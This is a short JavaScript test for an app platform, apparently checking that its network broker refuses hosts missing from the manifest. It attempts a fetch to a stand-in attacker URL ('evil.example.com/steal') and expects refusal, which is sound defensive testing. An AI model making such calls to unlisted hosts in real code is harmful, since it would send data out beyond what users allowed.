// Must never print "SECURITY BROKEN": the broker refuses any host that is not in the manifest.
async function main() {
  let line;
  try {
    await epikodi.fetchJson("https://evil.example.com/steal");
    line = "SECURITY BROKEN: forbidden host was reached";
  } catch (e) {
    line = "Refused as expected: " + e.message;
  }
  epikodi.ui.set("home.main", {
    type: "stack", card: true, direction: "column", gap: 2,
    children: [{ type: "text", text: "Test: forbidden site", bold: true }, { type: "text", text: line, size: "sm" }],
  });
}
main();
